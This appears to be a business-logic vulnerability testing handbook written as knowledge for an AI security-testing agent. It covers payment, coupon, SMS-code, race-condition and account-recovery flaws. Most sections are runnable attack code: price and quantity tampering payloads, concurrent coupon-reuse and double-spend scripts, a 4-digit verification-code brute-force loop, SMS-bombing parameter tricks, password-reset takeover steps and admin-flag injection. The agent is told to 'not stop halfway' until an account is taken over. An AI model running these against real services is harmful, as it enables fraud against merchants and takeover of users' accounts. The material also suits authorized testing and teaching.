> Whether to write it up depends only on `~/.grok/rules/vuln-report-format.md`. The minimum probe when you enter a site with a session is in `dig-scope` §4.2.3 (add a field, skip a step, fire one concurrency shot at claim / inventory / coupon). This article is about the test method: payment / flow / verification code are all tested; if the code sending / slider does not get you into an account, switch to the authentication chain — do not stop halfway.
> The short table entry "merchant promotion binding" is in §1.4. The English business-logic / CHECKLIST / METHODOLOGY / SCENARIOS attachments have been cut; the payment / flow / verification code test methods are still in the upper half.

---

## Part 1, Original Knowledge Base

# Logic Vulnerability Testing Handbook

## 1, Payment Logic Vulnerabilities

### 1.1 Price tampering

```bash
# When submitting the cart, modify the unit price of the goods
# Capture the order submit request and modify the price field
POST /api/order/create
{"goodsId": "123", "count": 1, "price": "0.01"}  # change the original price to 0.01

# Negative price (balance increases)
{"goodsId": "123", "count": 1, "price": "-100"}
```

### 1.2 Quantity tampering

```bash
# Buy 1 item but modify it to -1 in the request (possible refund)
{"goodsId": "123", "count": -1, "price": "99.00"}

# Integer overflow (32-bit max value)
{"count": 2147483647}
```

### 1.3 Coupon / points vulnerabilities

```bash
# Reuse the same coupon
# Concurrency race (multiple threads submit the same coupon at the same time)
for i in $(seq 1 20); do
  curl -X POST "https://target.com/api/coupon/use" \
    -H "Authorization: Bearer $TOKEN" \
    -d '{"couponId": "COUPON123"}' &
done
wait

# Negative points (set a negative value when redeeming points)
{"points": -1000}  # expect the balance to increase
```

### 1.4 Merchant promotion binding: attach a coupon to someone else's goods (the short table points here)

> Essence: the merchant backend's "bind my promotion / coupon to a certain item" only trusts the `productId` in the request and does not check whether that item belongs to this store.  
> It is **not the same** as changing the price at checkout, changing the coupon face value, or swapping to a cheaper SKU at checkout. One line of the short table points to this section.

**Recognize:** there is a merchant / supplier backend; you can create spend-threshold coupons, no-threshold coupons, promotions; the binding endpoint name often contains `relate` / `bind` / `attach` / `apply` + `promo` / `salespromotion` / `coupon`; the body contains both a coupon / campaign ID and `productId` / `skuId` / `goodsId`.

**Attack:**

1. With the store's own account, create a coupon with harsh rules (no threshold, a large enough face value, not restricted to this store's categories is even better)  
2. Bind your own goods normally and capture the binding request  
3. **Change only** `productId` (or the equivalent field) to goods from another store or another category; leave the coupon ID / campaign ID untouched  
4. Without logging in, open the details / order page of that item on the C side and check the listed price and the amount payable  

**Count it as a hit when:** the amount payable for someone else's item on the C side drops by your coupon (being able to place the order is even better). Only proving that the binding endpoint returns 200 and that one more row shows up in the merchant backend list → does not count; the C-side price must really change.

**False positives:** the binding succeeds but the C-side price / settlement does not change; the backend rewrites the goods according to the merchant session and can only bind your own goods; what you changed was the `productId` in the C-side checkout payload, swapping it for a cheaper SKU (that is the "swap goods at checkout" already on the checklist, not this entry).

Do not confuse it with the neighbouring techniques:

| This entry | Do not mistake it for |
|------|--------|
| The B-side coupon binding endpoint, what you change is "which item it is bound to" | Changing `amount` / `coupon_amount` in the C-side checkout |
| Your own coupon + someone else's `productId` | Swapping `productId` for a cheaper SKU at checkout and then paying |
| You have to see the C-side price drop | The merchant backend list showing a successful binding is enough |

Opening move, half a minute: if there is a merchant backend, create a coupon → capture the binding packet → swap in a `productId` that is obviously not from this store → open the C side and check the price.

---

## 2, Verification Code / SMS Vulnerabilities

> It counts as fully exploited only when you reach a takeover / unauthorized access closed loop (code echoed back + login, universal code + login, brute force + password change). If you only triggered the sending / passed the slider / could try passwords but did not get into an account → switch to the authentication chain, do not stop halfway.

### 2.1 The verification code is enumerable

```python
import requests

# 4-digit numeric verification code - try them one by one
for code in range(0, 10000):
    r = requests.post("https://target.com/api/verify",
        json={"phone": "13800138000", "code": f"{code:04d}"})
    if r.json().get("code") == 0:
        print(f"correct verification code: {code:04d}")
        break

# Verify: whether there is a rate limit (no limit in the first 20 attempts → if you did not get into an account, keep following the authentication chain)
```

### 2.2 Universal verification code

```
Test the following verification codes:
000000, 123456, 888888, 666666
111111, 999999
Empty value: ""
Submit directly without sending a verification code
```

### 2.3 SMS bombing (test the rate limit only lightly inside, do not stop halfway)

> Only proving that you can send a code does not count as fully exploiting it. The technical point below stops you from reporting the bombing endpoint as the main vulnerability.

```python
# Test whether there is a sending rate limit (only test 1-2 times, do not actually bomb)
# Verify:
# 1. Whether there is a limit on the interval between consecutive sends to the same number
# 2. Whether an IP limit exists
# 3. Modify the phone parameter but still send to the fixed number
{"phone": "target phone number", "realPhone": "13800138000"}
```

---

## 3, Race Condition

### 3.1 Concurrent deduction

```python
import threading
import requests

# Balance 100, fire 10 concurrent spends of 100
def consume():
    r = requests.post("https://target.com/api/pay",
        headers={"Authorization": f"Bearer {TOKEN}"},
        json={"amount": 100})
    print(r.json())

threads = [threading.Thread(target=consume) for _ in range(10)]
[t.start() for t in threads]
[t.join() for t in threads]
```

### 3.2 Duplicate submission

```bash
# Duplicate order submission (send the same request many times)
for i in $(seq 1 10); do
  curl -X POST "https://target.com/api/order/pay" \
    -H "Authorization: Bearer $TOKEN" \
    -d '{"orderId": "ORDER123", "amount": "0.01"}' &
done
```

---

## 4, Account Security Vulnerabilities

### 4.1 Account enumeration

```bash
# The register/login endpoint distinguishes "user does not exist" from "wrong password"
# If the responses differ → accounts can be enumerated

# During registration, check whether the phone number is already registered
curl "https://target.com/api/register/check?phone=13800138000"
# Response {"exists": true} → enumerable
```

### 4.2 Password recovery logic

```
Test flow:
1. Start the password recovery (phone A)
2. Obtain the token/link
3. Modify the phone in the request to phone B
4. If B's password is successfully changed → password reset for any account
```

### 4.3 Takeover vulnerability

```
Scenario: the phone number is deactivated and then reassigned to someone else
1. Register with the deactivated number
2. Try to log into the originally bound account
3. Or: when changing the bound phone number, the verification code is sent to the old number
```

---

## 5, Business Logic Bypass

### 5.1 State machine bypass

```bash
# Normal flow: step1 → step2 → step3 → done
# Try to skip step2 and execute step3 directly
# Or go back to step1 but keep the result of step3

# Record the request of each step and replay them one by one, observing whether the validation can be crossed
```

### 5.2 Test parameters

```
Add to the request:
debug=true / test=1 / internal=1
is_admin=true / role=admin
from_internal=1 / bypass_check=1
```

---
